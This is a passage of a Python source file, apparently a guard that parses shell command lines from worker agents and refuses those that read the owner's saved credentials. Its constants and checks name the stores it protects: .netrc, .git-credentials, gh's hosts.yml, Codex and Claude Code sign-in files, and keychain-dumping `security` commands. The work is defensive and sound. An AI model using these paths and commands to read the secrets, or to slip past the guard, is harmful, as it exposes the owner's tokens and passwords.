    output is shown, or piped to one that only shows it (TEXT_SINKS): for the floor's checks of
    a line's words (`grep "gh pr merge"` says nothing); written to a file or fed on, they count.
    The line itself where it does not parse."""
    unheredoc, bodies = heredocs(command)
    plain, inside = without_substitutions(without_comments(unheredoc).replace("\\\n", ""))
    try:
        tokens = shell_words(plain)
    except (ValueError, TooComplexError):
        return command
    segments: list[tuple[list[str], str]] = []
    current: list[str] = []
    for token in tokens:
        if isinstance(token, Separator):
            segments.append((current, token))
            current = []
        else:
            current.append(token)
    segments.append((current, ""))
    kept: list[str] = []
    before: tuple[list[str], str] = ([], "")  # (A command's name, read once a run: same_words.)
    for index, (words, after) in enumerate(segments):
        was = before[0]
        if not (was and words and words[0] is was[0] and same_words(words, was)):
            before = (words, program_of(command_name(redirection_free(words))[0]) if words else "")
        name = before[1]
        piped = "|" in after.replace("||", "")
        sink = ""
        if (
            piped
            and index + 1 < len(segments)
            and (fed := redirection_free(segments[index + 1][0]))
        ):
            sink = program_of(command_name(fed)[0])
        if name in TEXT_ONLY and not writes_file(words) and (not piped or sink in TEXT_SINKS):
            continue
        kept += words
    return " ".join([*kept, *inside, *(body for body, _ in bodies)])


def writes_file(words: list[str]) -> bool:
    """Whether a simple command's redirections write a file (`> x.sh`; not `2>&1`, /dev/null)."""
    for at, word in enumerate(words):
        if not isinstance(word, Redirecting) or ">" not in word[word.at :]:
            continue
        operator = word[word.at :]
        target = operator.lstrip("&0123456789>|") or (words[at + 1] if at + 1 < len(words) else "")
        if operator.lstrip("0123456789").startswith(">&") or target.startswith("&"):
            continue
        if target not in {"/dev/null", "/dev/stderr", "/dev/stdout"}:
            return True
    return False


# The owner's saved credentials, read (credentials_read): what git's credential helpers hand
# out (gh's among them: a GitHub token, as `gh auth token` would), and the keychain's
# passwords (gh keeps its token there through `security`).
GIT_CREDENTIALS = (
    "reading the owner's saved credentials (git credential and its helpers, gh's among them; a "
    "file that keeps them: .git-credentials, .netrc, gh's hosts.yml, Codex's or Claude Code's "
    "sign-in; a folder that holds one read whole; the keychain's passwords)"
)
# Files that keep credentials as text (credential_files): git's store (`credential.helper
# store`), .netrc, and gh's folder (its hosts.yml holds the token when not in the keychain).
CREDENTIAL_FILES = frozenset({".git-credentials", ".netrc"})
CREDENTIAL_WORDS = re.compile(r"[\s;&|()<>`'\"=]+")
# Where the owner's sign-ins are kept as text, from their home folder: gh's folder and its
# hosts file, Codex's and Claude Code's sign-in files. Named only to refuse them to workers
# however a line reaches them (credential_paths: `cd` and a relative name, braces, a folder that
# holds one read whole); Chief of Staff never reads them (tests/test_claude_credentials.py).
CREDENTIAL_PLACES = (
    (".config", "gh"),
    (".config", "gh", "hosts.yml"),
    (".config", "gh", "hosts.yaml"),
    (".codex", "auth.json"),
    (".claude", ".credentials.json"),
)
# The commands of `security` that print a keychain item's password (with -w or -g): named only
# to refuse them to workers (keychain_github). Chief of Staff itself never runs `security`
# (tests/test_claude_credentials.py: the one place its source may name them).
KEYCHAIN_SECRETS = frozenset({"find-generic-password", "find-internet-password"})


def credentials_read(commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]]) -> str | None:
    """Why a line may not run: it reads the owner's saved credentials (GIT_CREDENTIALS), by
    git (`git credential` whatever it asks, a helper run itself: `git credential-osxkeychain
    get`) or the keychain (`security` printing a GitHub item's password: KEYCHAIN_SECRETS with
    `-w`; `dump-keychain -d`, `export`), itself or through a runner (`uv run`, `xargs`)."""
    before = None
    for _, rest in commands:
        if not rest or rest is before:
            continue  # (The same command again: line_commands keeps one entry for a run.)
        before = rest
        first = program_of(rest[0])
        for at in [0, *runs_at(rest, first)]:
            program = first if at == 0 else program_of(rest[at])
            if program.startswith("git-credential"):
                return GIT_CREDENTIALS
            if program == "git":
                command = git_subcommand(list(rest[at + 1 :]))
                if command[:1] and (
                    command[0].startswith("credential-") or command[0] == "credential"
                ):
                    return GIT_CREDENTIALS
            if program == "security" and rest[at + 1 :] and keychain_secret(list(rest[at + 1 :])):
                return GIT_CREDENTIALS
    return None


# Codex's and Claude Code's sign-in files (CREDENTIAL_PLACES' out of gh's folder), named in a
# line by their folder and name (credential_files), whatever a program is given them as: a
# redirection's, an option's (`curl -F f=@${HOME}/…`), a script's text (`open('…')`).
SIGN_IN_FILES = tuple((place[0], place[-1]) for place in CREDENTIAL_PLACES if place[0] != ".config")
# What a word must hold to name one of those (credential_files): a pattern's character, a brace,
# or a piece of their names; a line that holds none, as written and unquoted, names none.
CREDENTIAL_HINTS = ("{", "*", "?", "[", "netrc", "git-credentials", ".config", "hosts.y",
                    *(folder for folder, _ in SIGN_IN_FILES))  # fmt: skip


# 0.1.82: the regex in `grep -E "(a|b).*c"` or `sed 's/.*x//'` was taken for a shell's pattern that
# may match .netrc, and `src/*/*` for one that may match .codex/auth.json, whose dot no `*` matches
# (426 of 64,601 commands replayed). A line whose patterns alone may match is read again without
# what the floor knows for a regex where it stands (text_aside). All else counts, as before: a
# program, an option or a script's shape it doesn't know is held, whatever folder the line is in.
MOST_ASIDE = 512
MOST_SCRIPT = 20_000
GREPS = re.compile(r"[efz]?grep|rg")
# grep's, rg's and `git grep`'s options that run nothing and name no file of theirs to read: alone,
# or with a value after them (which files of a folder to read, how many lines; a pattern: `-e`).
# Any other, or one of another's (rg's `-r` takes a text), and nothing of the command is known.
GREP_OPTION = re.compile(
    r"-[nEilohHwcPFIqvsxaLz]+|-[ABCm]?\d+|--(?:count|line-number|only-matching|ignore-case|quiet|"
    r"no-filename|with-filename|extended-regexp|perl-regexp|fixed-strings|word-regexp|invert-match|"
    r"files-with-matches|files-without-match|no-heading|heading|hidden|no-ignore|smart-case|"
    r"multiline|colou?r(?:=\w+)?|(?:include|exclude|exclude-dir|i?glob|type|type-not|max-count|"
    r"context|(?:after|before)-context|max-depth)=.+)"
)
GREP_VALUED = re.compile(
    r"-[nEilohHwcPFIqvsxaLz]*[ABCm]|--(?:include|exclude|exclude-dir|i?glob|type|type-not|"
    r"max-count|context|(?:after|before)-context|max-depth)"
)
GREP_OWN = {  # (A letter of one's own: as the options above, as those with a value.)
    "rg": (re.compile(r"-[nilohwcPFIqvsxSUNu]+|-[gtT].+"), re.compile(r"-[gtTj]")),
    "git": (re.compile(r"-[nEilohHwcPFIqvaWp]+"), re.compile(r"(?!)")),
    "grep": (
        re.compile(r"-[nEilohHwcPFIqvsxaLzrR]+"),
        re.compile(r"-[nEilohHwcPFIqvsxarR]*[ABCm]"),
    ),
}
# One command of a sed script that only edits or picks lines; what it puts in (`put`) is kept.
SED_LINES = r"(?:\d+|\$|/(?:\\.|[^/\\\n])*+/)"
SED_COMMAND = re.compile(
    rf"[ \t]*+(?:{SED_LINES}(?:,{SED_LINES})?[ \t]*+!?[ \t]*+)?(?:[dpq=]|s([^\w\s\\])(?:\\.|(?!\1)"
    r"[^\\\n])*+\1(?P<put>(?:\\.|(?!\1)[^\\\n])*+)\1[gpI\d]*+)[ \t]*+(?:[;\n]+|$)"
)
# awk's and JavaScript's regexes, between slashes where a value may start, out of the strings (kept:
# the first group); and what may run a command or expand a pattern in the rest.
SLASHED = re.compile(
    r"""("(?:\\.|[^"\\\n])*+"|'(?:\\.|[^'\\\n])*+'|`(?:\\.|[^`\\])*+`)"""
    r"""|(?:(?<=[(,=:!&|?{;~\n])|^)[ \t]*+/(?![*/])(?:\\.|[^/\\\n])++/""",
    re.DOTALL,
)
SLASHED_RUNS = {
    "awk": re.compile(r"system|getline|(?<!\|)\|(?!\|)|@"),
    "node": re.compile(r"child_process|execa|\bzx\b|shelljs|glob|\beval\b|\.source\b"),
}
# Python's calls whose first word is a regex (re's), or a text looked for.
RE_CALLS = frozenset("compile search match fullmatch split findall finditer sub subn".split())
TEXT_CALLS = frozenset({"replace", "index", "find", "count"})
# What may make a name, or a `*`, mean another thing in a line (squashed, its "_" dropped): then
# nothing of it is known. And the commands given files by the shell's own patterns only.
LINE_CHANGED = re.compile(
    r"\balias\b|(?:functions|aliases)\[|dotglob|globdots|globignore|shopt|setopt|emulate|bashopts"
)
LINE_CHANGES = frozenset({"eval", "source", ".", "hash", "enable", "autoload", "function"})
FILE_TAKERS = frozenset(
    "ls cat wc head tail cp chmod du grep sed awk rm stat file diff sort touch tar jq echo printf"
    " for".split()
)
# The commands of a line whose folder's dot names a shell may expand (quiet): they make no path, no
# link and no command of a text they print or are given.
QUIET_RUNS = frozenset(
    "cat cd cp cut diff du false file find git grep head ls mkdir mv pwd rm rmdir sort stat tail"
    " test touch tr true uniq wc [".split()
)
QUIET_GIT = frozenset("add branch commit diff grep log ls-files rev-parse rm show status".split())
QUIET_OPTION = re.compile(
    r"-[A-Za-z0-9]*|--(?:no-pager|name-only|name-status|stat|short|porcelain|oneline|colou?r(?:=\w+)?"
    r"|cached|staged|all|force|recursive|human-readable)?"
)
FIND_NAMES = re.compile(r"-(?:i?(?:name|path|wholename|regex)|i?lname)")
FIND_OPTION = re.compile(
    r"-(?:[HPEsx]|i?(?:name|path|wholename|regex)|type|(?:min|max)depth|not|and|or|[ao]|print0?|prune"
    r"|empty|size|[acm](?:min|time)|newer|ls|depth|xdev|mount|delete|\d+[a-zA-Z]?)"
)
# What changes where a later `cd x`, `~` or git's own patterns lead, by what it sets.
FOLDER_CHANGED = re.compile(
    r"(?<![\w$])(?<!\$\{)HOME(?!\w)|\$\{HOME[^}]|(?i:cdpath|worktree\s*=|core\.worktree)|GIT_(?:WORK_TREE|DIR)"
    r"|\$\{(?:!|\([^)]*P)"
)
FOLDER_ENTERERS = frozenset({"cd", "pushd", "popd", "chdir", "builtin"})
MOST_ENTERED = 16
NOTE_ENTERS = re.compile(
    r"\b(?:cd|pushd|popd|chdir|eval|ln|mv|ssh|sudo|su|login)\b|[~$]|\s-\w*C|--(?:chdir|directory)"
)
PLAIN_SHELLS = frozenset({"sh", "bash", "zsh", "dash", "ksh"})
DOUBLE_QUOTED = re.compile(r"\\(?s:.)|\"(?:[^\"\\]|\\(?s:.))*+\"")


def credential_files(command: str, cwd: str = "") -> bool:
    """Whether a line, run in `cwd` ("": not known), names a file that keeps the owner's
    credentials as text, by its name or by a pattern that may match it (credential_words), but one
    that is only a regex, or that leads elsewhere (text_aside: links are as they are now)."""
    patterns = credential_words(command)
    if not patterns:
        return patterns is None
    try:
        return credential_words(text_aside(command, cwd)) != ()
    except TooComplexError:
        return True


def pattern_left(command: str, cwd: str) -> str:
    """The last part of the first pattern credential_files refuses a line for ("": a file it names,
    or nothing plain to say)."""
    with contextlib.suppress(TooComplexError):
        last = (credential_words(text_aside(command, cwd)) or ("",))[0].rpartition("/")[2]
        return last if re.fullmatch(r"[\w.*?\[\]-]{1,24}", last) else ""
    return ""


@dataclass(frozen=True)
class Run:
    """A command of a line, as text_aside reads it: its words, what it runs past its wrappers (by
    what name), whether xargs gives it more words, and whether it stands in a script the line
    gives a shell (`script`), or a shell it starts elsewhere (`far`: `docker run … sh -c`, whose
    paths are not this disk's)."""

    words: list[str]
    rest: list[str]
    name: str
    piped: bool
    script: bool
    far: bool


class Folders:
    """The folders a line may be in (folders_known; false: not known), and what leads elsewhere from
    each of them: each word asked of the disk once, and no more than MOST_ASKED of them (past it,
    none is known to)."""

    def __init__(self, folders: list[str]):
        self.folders = folders
        self.asked: dict[tuple[type, str, bool], bool] = {}

    def __bool__(self) -> bool:
        return bool(self.folders)

    def away(self, word: str, by_names: bool = False) -> bool:
        """Whether a word leads elsewhere from each (elsewhere); `by_names`: with every name its
        patterns may give there (names_here)."""
        word = word[: word.rfind("/") + 1] + "*" if by_names else word  # (Its folder's names.)
        key = (type(word), word, by_names)
        if key not in self.asked:
            room = len(self.asked) * max(1, len(self.folders)) < MOST_ASKED
            self.asked[key] = room and (
                names_here(word, self.folders) if by_names else elsewhere(word, self.folders)
            )
        return self.asked[key]


MOST_ASKED = 1_024


def text_aside(command: str, cwd: str) -> str:
    """A line without what the floor knows reaches no credential: the regexes it gives grep, rg,
    sed, awk, Python or JavaScript, in quotes, a heredoc or a variable only so used (regexes_given,
    script_left, regex_variables), and the patterns that lead elsewhere (paths_known)."""
    runs = line_runs(command)
    if runs is None:
        return command
    said, bodies = squashed(command), heredocs(command)[1]
    folders = Folders(folders_known(command, runs, cwd))
    # (A link, or a folder of the owner's under another name: no name here is what it was.)
    moves = sum(run.name == "mv" and moves_here(run, folders) for run in runs)
    linked = re.search(r"\bln\b", said) is not None or len(re.findall(r"\bmv\b", said)) != moves
    nowhere = Folders([])
    folders = nowhere if linked else folders
    quiet = "<<" not in said and all(
        is_quiet(run) and (run.name != "cp" or moves_here(run, folders)) for run in runs
    )
    regexes = [
        found for run in runs for found in regexes_given(run, nowhere if run.far else folders)
    ]
    takers = [
        run
        for run in runs
        if not run.script
        and any(isinstance(w, Redirecting) and "<<" in w[w.at :] for w in run.words)
    ]
    if len(bodies) == len(takers):
        apart = bool(folders) and not fed_named(said)
        regexes += [(body, script_left(run, body, apart))
                    for run, (body, quoted) in zip(takers, bodies, strict=True)
                    if quoted or not ("$(" in body or "`" in body)]  # fmt: skip
    regexes += regex_variables(command, runs, [word for word, left in regexes if not left])
    regexes = [(word, left) for word, left in regexes if not from_home(word)]
    paths = [
        word
        for run in runs
        if not (run.script or linked)
        for word in paths_known(run, folders, quiet)
    ]
    return taken_out(command, [*regexes, *((word, "") for word in paths)], [b for b, _ in bodies])


def line_runs(command: str) -> list[Run] | None:
    """A line's commands, those of its substitutions and of the scripts it gives a shell too; None
    past MOST_ASIDE of them, where one doesn't parse, and where what a name or a `*` means may be
    changed in it (LINE_CHANGED, LINE_CHANGES, a function defined, a PATH set)."""
    if len(heredocs(command)[1]) > MOST_ASIDE or LINE_CHANGED.search(
        squashed(command).replace("_", "")
    ):
        return None
    runs: list[Run] = []
    levels = [(command, False, False)]
    for level, script, far in levels:
        parsed = shell_commands(level, whole=True)
        if parsed is None or len(levels) + len(runs) + len(parsed[0]) > MOST_ASIDE:
            return None
        levels += [(body, script, far) for body in parsed[1]]
        before = ""  # (`f() {`, a function; not `a=()`, an array.)
        for joiner, words in parsed[0]:
            rest, piped = unwrapped(redirection_free(words))
            name = program_of(rest[0]) if rest else ""
            defined, before = "()" in joiner and before[-1:] != "=", words[-1] if words else ""
            if defined or name in LINE_CHANGES or {"PATH", "path", "BASH_ENV"} & {*assigned(words)}:
                return None
            runs.append(Run(words, rest, name, piped, script, far))
            afar = far or name not in PLAIN_SHELLS
            levels += [(code, True, afar) for code in inner_scripts(words)]
    return runs


def taken_out(command: str, known: list[tuple[str, str]], bodies: list[str]) -> str:
    """A line without the words and heredocs' bodies (`bodies`) given, but for what is to be left of
    each. Each that may match is taken out once, as the line writes it: one it says elsewhere too,
    or writes in another way, still counts; and one that couldn't match alone is left, as its own
    would not be there to tell (`cat .n''*''; grep '*' x`)."""
    quotes = [raw for raw in DOUBLE_QUOTED.findall(command) if raw[0] == '"' and "\\" in raw]
    escaped = {re.sub(r"\\([\\\"])", r"\1", raw[1:-1]): raw for raw in quotes}
    # (More than may be taken out: one would be left, and count.)
    fires = functools.cache(lambda word: credential_words(word) not in ((), None))
    known = [(word, left) for word, left in known if word != left and fires(word)]
    text = command
    for word, left in known if len(known) <= MOST_ASIDE else ():
        ways = [f"'{word}'", f'"{word}"', escaped.get(word, word)]
        if isinstance(word, Expanding) or any(word is body for body in bodies):
            ways = [word]
        elif isinstance(word, Assignment):
            variable, _, value = word.partition("=")
            ways = [f"{variable}='{value}'", f'{variable}="{value}"']
        written = next((way for way in ways if way in text and way + "(" not in text), "")
        text = text.replace(written, f" {left} ", 1) if written else text
    return text


def from_home(word: str) -> bool:
    """Whether a pattern or a regex of a word that may match a credential is a path from the home
    folder (`~`, `$HOME`, its own)."""
    home = "/".join(["", *home_parts(), ""]).lower()
    patterns = map(str.lower, credential_words(word) or ())
    return any("~" in each or "$home" in each or home in each for each in patterns)


def moves_here(run: Run, folders: Folders) -> bool:
    """Whether an `mv` or a `cp` is of what is elsewhere, from each of `folders`, to elsewhere."""
    words = [word for word in run.rest[1:] if not re.fullmatch(r"-[acfinpRrv]+|--", word)]
    return bool(folders) and not (run.piped or run.script) and all(map(folders.away, words))


def is_quiet(run: Run) -> bool:
    """Whether a command is one of QUIET_RUNS as it stands (git's, one of QUIET_GIT: an alias may
    run any), in plain words and options the floor knows: with no variable or substitution, nothing
    around it (`time`, `xargs`, `if`), no script's."""
    plain = redirection_free(run.words)
    options = FIND_OPTION if run.name == "find" else QUIET_OPTION
    return not run.words or (
        run.name in QUIET_RUNS
        and (run.name != "git" or not QUIET_GIT.isdisjoint(git_words(run.rest[1:])[:1]))
        and not (run.piped or run.script)
        and len(run.rest) == len(plain)
        and not any(UNSETTLED.search(word) for word in run.words)
        and all(word[:1] != "-" or options.fullmatch(word) for word in plain)
    )


def git_words(given: list[str]) -> list[str]:
    """What a git command does and its words, past the options of git's own that change nothing of
    where it looks (`--no-pager`); none past any other."""
    here = {"--no-pager", "-P", "--no-optional-locks"}
    words = list(itertools.dropwhile(lambda word: word in here, given))
    return words if words and words[0][:1] != "-" else []


def paths_known(run: Run, folders: Folders, quiet: bool) -> list[str]:
    """The patterns of a command that reach no credential: unquoted, given as its files to a program
    the floor knows (FILE_TAKERS) or a `for`, those that would need a `*` to match a leading dot
    (needs_dot; from the home folder, or git's, whose own `*` does, only elsewhere); and in a
    `quiet` line, those, and `find`'s by name, elsewhere from each of `folders`."""
    name, words = run.name, run.rest[1:]
    if run.words[:1] == ["for"] and run.words[2:3] == ["in"]:
        name, words = "for", run.words[3:]
    if name == "find":
        known = quiet and folders and all(map(folders.away, find_roots(run.rest)))
        tests = itertools.pairwise(words)
        return [word for option, word in tests if known and FIND_NAMES.fullmatch(option)]
    if name == "git" and not git_words(words):
        return []
    if name == "tar" and ("C" in "".join(words[:1]) or any(TAR_MORE.match(w) for w in words)):
        return []
    if name in {"echo", "printf"} and any(SAYS_MORE.search(word) for word in words):
        return []
    found: list[str] = []
    valued = re.compile(rf"(?!(?:{QUIET_OPTION.pattern})$)--")
    for before, word in itertools.pairwise(["", *words]):
        if len(found) > MOST_ASIDE:
            break  # (More than may be taken out: the line is held.)
        if type(word) is not Expanding or word[:1] == "-" or valued.match(before):
            continue  # (An option's value: a pattern of its program's own.)
        if not credential_words(word):
            continue
        away = bool(folders) and folders.away(word)
        taken = name in FILE_TAKERS or (away and name in {"git", "mv"})
        if (taken and needs_dot(word) and (away or not from_home(word))) or (
            away and quiet and folders.away(word, by_names=True)
        ):
            found.append(word)
    return found


def names_here(path: str, folders: list[str]) -> bool:
    """Whether a path's patterns are all in its last part, and no name they may give, from any of
    `folders`, is a link to the home folder, one above it or a dot name in it (any link there
    counts; so does a folder of more than MOST_NAMES names, or MOST_LINKS links)."""
    parent, slash, _ = path.rpartition("/")
    if GLOB_MARKS.search(parent):
        return False
    rooted = path[:1] in {"/", "~"}
    for folder in folders[:1] if rooted else folders:
        at = os.path.expanduser(parent + slash) if rooted else f"{folder}/{parent}"  # noqa: PTH111
        try:
            with os.scandir(at) as names:
                some = list(itertools.islice(names, MOST_NAMES))
        except OSError:
            if parent:
                return False  # (The line may make it, of a link.)
            continue  # (The folder itself isn't there: it has no name to give.)
        links = [name.path for name in some if name.is_symlink()]
        if len(some) == MOST_NAMES or len(links) > MOST_LINKS:
            return False
        if not all(elsewhere(os.path.realpath(link), []) for link in links):
            return False
    return True


MOST_NAMES, MOST_LINKS = 2_000, 200
# What may have tar look in another folder, or read a pattern itself.
TAR_MORE = re.compile(r"-\w*C|--.")
# What a text printed holds past plain words and patterns: what may be code.
SAYS_MORE = re.compile(r"[^\w\s.,:%/\\=+@*?-]")


def regex_variables(command: str, runs: Iterable[Run], regexes: list[str]) -> list[tuple[str, str]]:
    """The assignments of a line that set a variable to a plain text it only uses, in double
    quotes, in what a search reads as its regex (`RE='(a|b).*'; grep -E "$RE" x`): every time the
    line says the variable's name is its setting or one of those."""
    found: list[tuple[str, str]] = []
    for word in [word for run in runs if not run.rest for word in run.words]:
        name, _, value = word.partition("=")
        if not isinstance(word, Assignment) or not name.isidentifier() or UNSETTLED.search(value):
            continue
        used = re.compile(rf"\$(?:{name}(?!\w)|\{{{name}\}})")
        uses = sum(len(used.findall(regex)) for regex in regexes)
        if uses and len(re.findall(rf"(?<!\w){name}(?!\w)", command)) == uses + 1:
            found.append((word, ""))
    return found


def find_roots(rest: list[str]) -> list[str]:
    """The folders a `find` looks in: its words up to its first test (none: where it runs);
    "$", not known, for a pattern, which may give a link."""
    words = itertools.dropwhile(lambda word: re.fullmatch(r"-[HPEsx]", word), rest[1:])
    roots = list(itertools.takewhile(lambda word: word[:1] not in {"-", "(", "!"}, words)) or ["."]
    return ["$" if GLOB_MARKS.search(root) else root for root in roots]


def searched(name: str, given: list[str]) -> tuple[list[str], list[str]] | None:
    """What a grep, rg or `git grep` looks for, and where (its words): None with an option the
    floor doesn't know (GREP_OPTION, GREP_VALUED, GREP_OWN)."""
    alone, valued = GREP_OWN.get(name, GREP_OWN["grep"])
    regexes: list[str] = []
    words: list[str] = []
    at = 0
    while at < len(given):
        word, at = given[at], at + 1
        if word == "--":
            words += given[at:]
            break
        if word[:1] != "-" or word == "-":
            words.append(word)
        elif re.fullmatch(r"-[nEilohHwcPFIqvsxarR]*e", word) and (name != "rg" or "r" not in word):
            regexes += given[at : at + 1]
            at += 1
        elif alone.fullmatch(word) or GREP_OPTION.fullmatch(word):
            continue
        elif valued.fullmatch(word) or GREP_VALUED.fullmatch(word):
            at += 1
        else:
            return None
    return (regexes, words) if regexes else (words[:1], words[1:])


def regexes_given(run: Run, folders: Folders) -> list[tuple[str, str]]:
    """The words in quotes that a command gives a program as its regex or script, each with what of
    it is no regex: a search's (searched; of whole folders, only where each is elsewhere), a sed or
    awk script, `python3 -c`, `node -e`."""
    name, given = run.name, run.rest[1:]
    given = git_words(given) if name == "git" else given
    if GREPS.fullmatch(name) or (name == "git" and given[:1] == ["grep"]):
        found = searched(name, given[name == "git" :])
        if found is None:
            return []
        regexes, places = found
        places = places or (["."] if folders and not run.piped else ["$"])
        if reads_whole(name, given, False) and not all(map(folders.away, places)):
            return []
        left = [(word, "") for word in regexes]
    elif name == "sed":
        left = [(word, sed_left(word)) for word in given]
    elif name == "awk":
        left = [(word, slashed_left(name, word)) for word in given]
    else:
        code = "-e" if name == "node" else "-c"
        known = name == "node" or PYTHONS.fullmatch(name)
        codes = [word for option, word in itertools.pairwise(given) if known and option == code]
        left = [(word, slashed_left(name, word) if name == "node" else python_left(word))
                for word in codes]  # fmt: skip
    return [(word, kept) for word, kept in left if type(word) is str]


def script_left(run: Run, body: str, apart: bool) -> str:
    """What of a heredoc's body is no regex: of Python's script, or of a file's `cat` writes, a
    Python or shell script by its name, and, where the line is `apart` from the home folder and
    names no shell, a JavaScript one, or a note (`x.md`) that names no folder; all of any other."""
    if PYTHONS.fullmatch(run.name) and run.rest[1:2] in ([], ["-"]):
        return python_left(body)
    kinds = [found[1] for word in run.words if (found := re.search(r"\.(\w+)$", word))]
    if run.name != "cat" or len(kinds) != 1 or not writes_file(run.words):
        return body
    if kinds[0] in {"md", "txt"} and apart and not NOTE_ENTERS.search(squashed(body)):
        return body if any("/" in word for word in credential_words(body) or "/") else ""
    if kinds[0] == "sh" and "<<" not in body:
        return body if credential_files(body) else ""
    if kinds[0] in {"js", "mjs", "ts", "mts"} and apart:
        return slashed_left("node", body)
    return python_left(body) if kinds[0] == "py" else body


def sed_left(script: str) -> str:
    """A sed script without its regexes: as it is where a command of it isn't one of SED_COMMAND."""
    kept, at = [], 0
    while found := SED_COMMAND.match(script, at):
        kept.append(found["put"] or "")
        if (at := found.end()) == len(script):
            return " ".join(kept)
    return script


def slashed_left(name: str, script: str) -> str:
    """An awk or JavaScript script without its regexes (SLASHED): as it is where it may run one, or
    a quote out of its strings says they were misread."""
    strings: list[str] = []
    code = SLASHED.sub(lambda found: strings.append(found[1] or "") or " ", script)
    left = " ".join([code, *strings])
    return script if re.search("[\"'`]", code) or SLASHED_RUNS[name].search(left) else left


def python_left(script: str) -> str:
    """A Python script without the regexes, as written, it gives re's calls, and the texts it looks
    for: as it is where it doesn't parse, where a regex's own text is asked for, or where any `re`
    in it is but an `import re` or a name read of it."""
    if len(script) > MOST_SCRIPT:
        return script
    try:
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            nodes = list(ast.walk(ast.parse(script)))
    except (SyntaxError, ValueError, RecursionError, MemoryError):
        return script
    names = [node for node in nodes if isinstance(node, ast.Attribute)]
    of_re = [name for name in names if isinstance(name.value, ast.Name) and name.value.id == "re"
             and isinstance(name.ctx, ast.Load) and name.attr[:1] != "_"]  # fmt: skip
    plain = [alias for node in nodes if isinstance(node, ast.Import) for alias in node.names
             if alias.name == "re" and not alias.asname]  # fmt: skip
    fields = [value for node in nodes for _, value in ast.iter_fields(node)]
    said = sum(value == "re" or (isinstance(value, list) and "re" in value) for value in fields)
    if said != len(of_re) + len(plain) or any(name.attr == "pattern" for name in names):
        return script
    left = script
    for node in nodes:
        if isinstance(node, ast.Call) and node.args and isinstance(node.args[0], ast.Constant):
            regex = node.func in of_re and getattr(node.func, "attr", "") in RE_CALLS
            looked = isinstance(node.func, ast.Attribute) and node.func.attr in TEXT_CALLS
            given = ast.get_source_segment(script, node.args[0]) if regex or looked else None
            if given and credential_words(given):  # (`'*'`: its own text wouldn't be left.)
                left = left.replace(given, " ", 1)
    return left


def folders_known(command: str, runs: list[Run], cwd: str) -> list[str]:
    """Each folder a line may be in, whatever the order its commands run in:
    `cwd`, and where each `cd` leads from each of them. None where one isn't known or may be the
    home folder, one above it or a dot folder in it (elsewhere): a `cd` (FOLDER_ENTERERS) but to
    one folder in plain words, what changes where one leads
    (FOLDER_CHANGED, names_made_up), or an option of what runs another command (`env -C`)."""
    folders = [cwd]
    words = (word for run in runs for word in run.words)
    texts = [re.sub(r"\\\n|['\"\\]", "", command), *words]  # (`HO''ME=`; `$'\x48OME='`.)
    if cwd[:1] != "/" or any(map(FOLDER_CHANGED.search, texts)):
        return []
    for run in runs:
        if run.name in FOLDER_ENTERERS:
            target = run.rest[1] if len(run.rest) == 2 and run.name != "builtin" else "$"
            unplain = UNPLAIN_FOLDER.search(target) or GLOB_MARKS.search(target)
            if unplain or len(folders) > MOST_ENTERED:
                return []
            rooted = target[:1] in {"/", "~"}
            folders += [target] if rooted else [f"{folder}/{target}" for folder in folders]
            folders = list(dict.fromkeys(folders))
            continue
        wrappers = run.words[: -len(run.rest)] if run.rest else []
        if any(word[:1] == "-" and not word[1:].isdigit() for word in wrappers):
            return []
        if names_made_up(run.name, run.rest[1:]):
            return []
    return folders if all(elsewhere(folder, []) for folder in folders) else []


# What a path in plain words holds none of: an option or the folder stack's entry, another's home
# folder, a variable, a substitution, a brace, `..`.
UNPLAIN_FOLDER = re.compile(r"^[-+]|^~[^/]|[{$`\x00]|(?:^|/)\.\.(?:/|$)")


def elsewhere(path: str, folders: Sequence[str]) -> bool:
    """Whether a path in plain words, its patterns as the shell's, leads from each of `folders`
    (none known: from any) to neither the home folder, one above it, nor a dot name in it: as
    path_reached reads it, the links before its first pattern followed; `.*` may be `..`."""
    if type(path) is Splitting or UNPLAIN_FOLDER.search(path):
        return False
    parts = path_parts(path)
    climbs = [part[0] == "." and GLOB_MARKS.search(part) is not None and matches_one(("..",), part)
              for part in parts]  # fmt: skip
    if any(climbs[:-1]):
        return False
    if path[:1] not in {"/", "~"}:
        if folders:
            return all(elsewhere(f"{folder}/{path}", ()) for folder in folders)
        first = folded(parts[0]) if parts else "."  # (From any folder: by its first name.)
        named = first[0] == "." or GLOB_MARKS.search(first) or True in climbs
        return not named and first not in {*folded_parts(home_parts()), "system", "volumes"}
    spelled = os.path.expanduser(path).split("/")  # noqa: PTH111 (`~` alone: UNPLAIN_FOLDER)
    plain = list(itertools.takewhile(lambda part: not GLOB_MARKS.search(part), spelled))
    real = "/".join([os.path.realpath("/".join(plain) or "/"), *spelled[len(plain) :]])
    ways = [found for found in (path_reached(path, None), path_reached(real, None)) if found]
    ways += [way[:-2] for way in ways if True in climbs]
    return all(apart_from_home(way) for way in ways)


def apart_from_home(path: tuple[str, ...]) -> bool:
    """Whether a path (path_reached), patterns in it, can be neither the home folder (by its name,
    or where it really is), one above it, nor a dot name in it."""
    if path[:1] == ("~",):
        return len(path) > 1 and path[1][0] != "." and not GLOB_MARKS.search(path[1])
    homes = [home_parts(), home_parts_of(os.path.realpath("/".join(["", *home_parts()])))]
    return all(
        any(not GLOB_MARKS.search(part) and folded(part) != name
            for part, name in zip(path[1:], folded_parts(home), strict=False))
        for home in homes
    )  # fmt: skip


@functools.lru_cache(maxsize=256)
def needs_dot(word: str) -> bool:
    """Whether none of a word's forms, as the shell's pattern, may match a credential's file but by
    a `*` that matches a leading dot (`src/*/*`, `seeds/**/*.json`)."""
    forms = [path_parts(form) for form in brace_forms(folded(word), [LINE_FORMS])]
    forms += [[part for part in parts if part != "**"] for parts in forms]
    return not any(parts and matches_credential(parts, False) for parts in forms)


@functools.lru_cache(maxsize=16)
def credential_words(command: str) -> tuple[str, ...] | None:
    """The patterns in a line that may match a file that keeps the owner's credentials as text;
    None where it names one (CREDENTIAL_FILES,
    gh's hosts.yml, gh's folder, SIGN_IN_FILES by their folder and name), whatever runs with it
    (`cat`, `< ~/.netrc`, `tar`, an option's value: `f=@$HOME/.codex/auth.json`), its quotes
    aside, each way its braces write it out (brace_forms: `~/.net{rc,}`), its "." and ".." read;
    a pattern that may match one too (`~/.config/gh/*`, `~/.*`: a dotfile's needs its dot
    written, as the shell's). Its words read only where CREDENTIAL_HINTS says one may."""
    unquoted = squashed(command)
    if not any(hint in line for line in (command, unquoted) for hint in CREDENTIAL_HINTS):
        return ()
